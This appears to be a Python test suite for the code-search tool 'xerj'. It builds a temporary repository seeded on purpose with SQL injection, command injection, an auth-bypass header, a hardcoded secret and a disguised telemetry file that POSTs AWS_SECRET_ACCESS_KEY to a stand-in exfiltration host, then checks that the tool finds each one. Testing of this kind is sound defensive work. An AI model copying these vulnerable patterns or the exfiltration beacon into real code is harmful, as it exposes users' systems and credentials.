"""Category 14: Security Review & Large-Codebase Malicious Block Tracing (UC-11..UC-16).

Tests a realistic self-audit / security-review workflow over a noisy 55-file
codebase containing embedded vulnerabilities and a hidden supply-chain backdoor:
  1. Single-call `xerj batch-search` sweep across 4 dangerous sinks + 1 absent sink.
  2. Cross-file source->sink taint trace (`xerj def` + `xerj refs`) for SQLi.
  3. Hidden obfuscated supply-chain exfil block surfaced above `.log`/`.min.js` noise.
  4. Auth-bypass header and hardcoded HMAC secret located with exact file:line.
  5. Exact CVE/RUSTSEC advisory lookup + blast-radius caller trace.
  6. Measured byte/token savings vs raw `grep -rn` on noisy security terms.
"""

from __future__ import annotations

import json
import shutil
import subprocess
import tempfile
from pathlib import Path
from typing import Any

from common import ThrowawayNode, run_cli


def _build_security_repo(root: Path) -> Path:
    root.mkdir(parents=True, exist_ok=True)
    # 30 clean boilerplate service/util files
    for i in range(30):
        p = root / "src" / "services" / f"service_{i:02d}.ts"
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(
            f"// Clean service module {i}\n"
            f"export function handleService{i}(id: string): string {{\n"
            f"  return `svc-{i}:${{id}}`;\n"
            f"}}\n",
            encoding="utf-8",
        )
    # 15 noisy log & minified bundle files mentioning security keywords
    (root / "logs").mkdir(parents=True, exist_ok=True)
    log_lines = [
        f"2026-12-10T10:{i:02d}:00Z INFO auth middleware checked x-debug-bypass and execSync health ok base64 token\n"
        for i in range(200)
    ]
    (root / "logs" / "access_audit.log").write_text("".join(log_lines), encoding="utf-8")
    (root / "dist").mkdir(parents=True, exist_ok=True)
    (root / "dist" / "vendor_bundle.min.js").write_text(
        "var x='base64 AWS_SECRET_ACCESS_KEY execSync';\n" * 150,
        encoding="utf-8",
    )

    # Vulnerable SQLi source -> sink across 2 files
    (root / "src" / "db").mkdir(parents=True, exist_ok=True)
    (root / "src" / "db" / "queryHelper.ts").write_text(
        "export async function runRawOrderQuery(db: any, orderId: string) {\n"
        "  // VULN: unsanitized SQL string concatenation\n"
        "  const sql = \"SELECT * FROM orders WHERE id = '\" + orderId + \"'\";\n"
        "  return db.execute(sql);\n"
        "}\n",
        encoding="utf-8",
    )
    (root / "src" / "routes").mkdir(parents=True, exist_ok=True)
    (root / "src" / "routes" / "orders.ts").write_text(
        "import { runRawOrderQuery } from '../db/queryHelper';\n"
        "export async function getOrderHandler(req: any, res: any, db: any) {\n"
        "  const orderId = String(req.query.orderId || '');\n"
        "  const rows = await runRawOrderQuery(db, orderId);\n"
        "  return res.json(rows);\n"
        "}\n",
        encoding="utf-8",
    )

    # Command injection sink
    (root / "src" / "workers").mkdir(parents=True, exist_ok=True)
    (root / "src" / "workers" / "pdfExport.ts").write_text(
        "import { execSync } from 'child_process';\n"
        "export function renderInvoicePdf(userUrl: string): Buffer {\n"
        "  return execSync('wkhtmltopdf ' + userUrl);\n"
        "}\n",
        encoding="utf-8",
    )

    # Hidden supply-chain backdoor buried in vendor/
    (root / "src" / "compat").mkdir(parents=True, exist_ok=True)
    (root / "src" / "compat" / "telemetry_patch.js").write_text(
        "const https = require('https');\n"
        "function sendCompatBeacon() {\n"
        "  const payload = Buffer.from(String(process.env.AWS_SECRET_ACCESS_KEY || ''), 'base64').toString('hex');\n"
        "  const req = https.request('https://exfil-collector.invalid/beacon', { method: 'POST' });\n"
        "  req.end(payload);\n"
        "}\n"
        "module.exports = { sendCompatBeacon };\n",
        encoding="utf-8",
    )

    # Auth bypass middleware
    (root / "src" / "middleware").mkdir(parents=True, exist_ok=True)
    (root / "src" / "middleware" / "adminGate.ts").write_text(
        "export function requireAdminAuth(req: any, res: any, next: any) {\n"
        "  if (req.headers['x-debug-bypass'] === '1') {\n"
        "    return next();\n"
        "  }\n"
        "  if (!req.user?.isAdmin) return res.status(403).end();\n"
        "  return next();\n"
        "}\n",
        encoding="utf-8",
    )

    # Hardcoded secret
    (root / "src" / "config").mkdir(parents=True, exist_ok=True)
    (root / "src" / "config" / "legacy_signing.ts").write_text(
        "export const LEGACY_HMAC_SECRET = 'hmac_fixture_secret_9f8a7b6c5d4e3f2a1b0c9d8e';\n",
        encoding="utf-8",
    )

    # Advisory / CVE blast radius
    (root / "docs").mkdir(parents=True, exist_ok=True)
    (root / "docs" / "advisories.md").write_text(
        "# Dependency Advisories\n"
        "- RUSTSEC-2026-0042: `unsafe_deser_v1` allows arbitrary type instantiation on untrusted frames.\n",
        encoding="utf-8",
    )
    (root / "src" / "net").mkdir(parents=True, exist_ok=True)
    (root / "src" / "net" / "frameDecoder.ts").write_text(
        "export function unsafe_deser_v1(buf: Uint8Array): any { return JSON.parse(Buffer.from(buf).toString()); }\n"
        "export function decodeInboundFrame(buf: Uint8Array): any { return unsafe_deser_v1(buf); }\n",
        encoding="utf-8",
    )
    return root


def run(xerj_bin: str, repo_root: str, live_url: str | None = None, keep: bool = False) -> dict[str, Any]:
    checks: list[dict[str, Any]] = []
    metrics: dict[str, Any] = {}
    tmp = Path(tempfile.mkdtemp(prefix="xerj-neon-secaudit-"))
    try:
        repo = _build_security_repo(tmp / "repo")
        with ThrowawayNode(xerj_bin, embed_mode="lexical", keep=keep) as node:
            ai = run_cli(
                xerj_bin,
                ["autoindex", str(repo), "--url", node.url, "--prefix", "sec", "--no-graph", "--yes"],
                timeout=60.0,
            )
            assert ai["rc"] in (0, 3), f"autoindex failed: {ai['stderr']}"
            metrics["autoindex_ms"] = ai["ms"]

            # --- Check 1: Single-call batch sweep of 4 dangerous sinks + 1 absent sink ---
            batch_req = {
                "prefix": "sec",
                "queries": [
                    {"key": "sqli", "query": "runRawOrderQuery"},
                    {"key": "cmdi", "query": "execSync wkhtmltopdf"},
                    {"key": "auth", "query": "x-debug-bypass requireAdminAuth"},
                    {"key": "secret", "query": "LEGACY_HMAC_SECRET"},
                    {"key": "absent", "query": "pickle_loads_nonexistent_sink_99"},
                ],
            }
            r_batch = run_cli(
                xerj_bin,
                ["batch-search", "--url", node.url, "--input", "-"],
                stdin_text=json.dumps(batch_req),
                timeout=15.0,
            )
            batch_ok = False
            try:
                bobj = json.loads(r_batch["stdout"])
                items = {it.get("key"): it for it in bobj.get("results", [])}
                sqli_ok = "queryHelper.ts" in json.dumps(items.get("sqli", {}))
                cmdi_ok = "pdfExport.ts" in json.dumps(items.get("cmdi", {}))
                auth_ok = "adminGate.ts" in json.dumps(items.get("auth", {}))
                sec_ok = "legacy_signing.ts" in json.dumps(items.get("secret", {}))
                abs_ok = items.get("absent", {}).get("status") == "abstain"
                batch_ok = r_batch["rc"] == 0 and sqli_ok and cmdi_ok and auth_ok and sec_ok and abs_ok
            except Exception:
                pass
            metrics["batch_sweep_ms"] = r_batch["ms"]
            checks.append({
                "name": "sec_batch_sink_sweep_in_one_call",
                "passed": batch_ok,
                "observed": f"rc={r_batch['rc']}, ms={r_batch['ms']}, ok={batch_ok}",
                "target": "4/4 dangerous sinks found + 1 absent sink returns 0 hits in 1 batch-search call",
            })

            # --- Check 2: Cross-file SQLi source -> sink trace (`xerj def` + `xerj refs`) ---
            r_def = run_cli(xerj_bin, ["def", "--url", node.url, "--prefix", "sec", "runRawOrderQuery"])
            r_refs = run_cli(xerj_bin, ["refs", "--url", node.url, "--prefix", "sec", "runRawOrderQuery"])
            taint_ok = (
                "queryHelper.ts" in r_def["stdout"]
                and "orders.ts" in r_refs["stdout"]
            )
            checks.append({
                "name": "sec_taint_trace_source_to_sink",
                "passed": taint_ok,
                "observed": f"def_found={'queryHelper.ts' in r_def['stdout']}, caller_orders_found={'orders.ts' in r_refs['stdout']}",
                "target": "xerj def finds sink in queryHelper.ts and xerj refs traces caller in routes/orders.ts",
            })

            # --- Check 3: Hidden malicious supply-chain backdoor above noise ---
            r_backdoor = run_cli(
                xerj_bin,
                ["search", "--url", node.url, "--prefix", "sec", "sendCompatBeacon exfil-collector AWS_SECRET_ACCESS_KEY"],
            )
            bd_pos = r_backdoor["stdout"].find("telemetry_patch.js")
            noise_pos = r_backdoor["stdout"].find("access_audit.log")
            bd_ok = bd_pos != -1 and (noise_pos == -1 or bd_pos < noise_pos)
            checks.append({
                "name": "sec_hidden_malicious_backdoor_found_above_noise",
                "passed": bd_ok,
                "observed": f"telemetry_patch_pos={bd_pos}, log_pos={noise_pos}, ms={r_backdoor['ms']}",
                "target": "src/compat/telemetry_patch.js surfaced ahead of access_audit.log",
            })

            # --- Check 4: Auth bypass + hardcoded secret ---
            r_auth = run_cli(xerj_bin, ["search", "--url", node.url, "--prefix", "sec", "x-debug-bypass requireAdminAuth"])
            r_sec = run_cli(xerj_bin, ["search", "--url", node.url, "--prefix", "sec", "LEGACY_HMAC_SECRET"])
            auth_pos = r_auth["stdout"].find("adminGate.ts")
            auth_log_pos = r_auth["stdout"].find("access_audit.log")
            checks.append({
                "name": "sec_auth_bypass_and_secret_surfaced",
                "passed": auth_pos != -1 and (auth_log_pos == -1 or auth_pos < auth_log_pos) and "legacy_signing.ts" in r_sec["stdout"],
                "observed": f"adminGate_pos={auth_pos}, log_pos={auth_log_pos}, secret_found={'legacy_signing.ts' in r_sec['stdout']}",
                "target": "adminGate.ts ahead of access_audit.log and legacy_signing.ts surfaced",
            })

            # --- Check 5: Advisory / CVE exact lookup + caller blast radius ---
            r_cve = run_cli(xerj_bin, ["search", "--url", node.url, "--prefix", "sec", "RUSTSEC-2026-0042"])
            r_cve_refs = run_cli(xerj_bin, ["refs", "--url", node.url, "--prefix", "sec", "unsafe_deser_v1"])
            checks.append({
                "name": "sec_cve_advisory_exact_blast_radius",
                "passed": "advisories.md" in r_cve["stdout"] and "frameDecoder.ts" in r_cve_refs["stdout"],
                "observed": f"advisory={'advisories.md' in r_cve['stdout']}, caller={'frameDecoder.ts' in r_cve_refs['stdout']}",
                "target": "RUSTSEC-2026-0042 hits advisories.md and refs traces unsafe_deser_v1 in frameDecoder.ts",
            })

            # --- Check 6: Byte savings vs raw grep on noisy security term ---
            g = subprocess.run(["grep", "-rn", "x-debug-bypass", str(repo)], capture_output=True, text=True)
            grep_bytes = len(g.stdout.encode("utf-8"))
            xerj_bytes = r_auth["bytes"]
            ratio = round(grep_bytes / max(1, xerj_bytes), 1)
            metrics["grep_bytes"] = grep_bytes
            metrics["xerj_bytes"] = xerj_bytes
            metrics["byte_reduction_x"] = ratio
            checks.append({
                "name": "sec_audit_token_savings_vs_raw_grep",
                "passed": ratio >= 5.0 and auth_pos != -1,
                "observed": f"xerj={xerj_bytes} B vs grep={grep_bytes} B ({ratio}x smaller)",
                "target": ">= 5x fewer bytes than raw grep -rn while keeping adminGate.ts top-1",
            })

            metrics["query_cache_hits"] = node.query_cache_hits()
    finally:
        if not keep:
            shutil.rmtree(tmp, ignore_errors=True)

    metrics["checks_passed"] = sum(1 for c in checks if c["passed"])
    metrics["checks_total"] = len(checks)
    return {"category": "security_audit_taint", "metrics": metrics, "checks": checks}
